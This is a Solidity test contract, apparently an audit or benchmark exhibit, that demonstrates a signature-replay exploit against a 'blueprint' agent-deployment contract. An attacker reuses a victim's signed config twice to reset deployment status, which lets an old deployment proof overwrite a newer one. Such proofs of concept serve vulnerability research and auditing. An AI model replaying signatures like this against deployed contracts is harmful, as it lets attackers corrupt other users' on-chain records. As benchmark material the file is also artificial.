// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L06_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    string private constant CONFIG = "config1";
    string private constant SERVER = "app.crestal.network";

    address private alice;
    address private bob;
    bytes32 private projId;
    bytes32 private reqId;

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);
        bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        bytes memory sig = _signConfig();
        _attack(sig);
    }

    function _setup() private {
        // Normal protocol configuration: enable token, zero cost for updates.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        projId = keccak256("proj");
        vm.prank(alice);
        reqId = blueprint.createAgentWithToken(
            projId, "proposal", address(0), "server", address(mockToken)
        );

        vm.startPrank(workerAddress);
        blueprint.submitDeploymentRequest(projId, reqId);
        blueprint.submitProofOfDeployment(projId, reqId, "proof1");
        vm.stopPrank();
    }

    function _signConfig() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _attack(bytes memory sig) private {
        // Bob applies Alice's signed config, resetting GeneratedProof -> Pickup.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projId, reqId, CONFIG, sig
        );

        // Worker submits a new proof.
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projId, reqId, "proof2");
        assertEq(blueprint.getDeploymentProof(reqId), "proof2");

        // Bob replays the exact same signature, resetting status again.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projId, reqId, CONFIG, sig
        );

        // Worker can now overwrite proof2 with the old proof1.
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projId, reqId, "proof1");

        // Harmful outcome: the old proof has replaced the newer proof.
        assertEq(blueprint.getDeploymentProof(reqId), "proof1");
    }
}
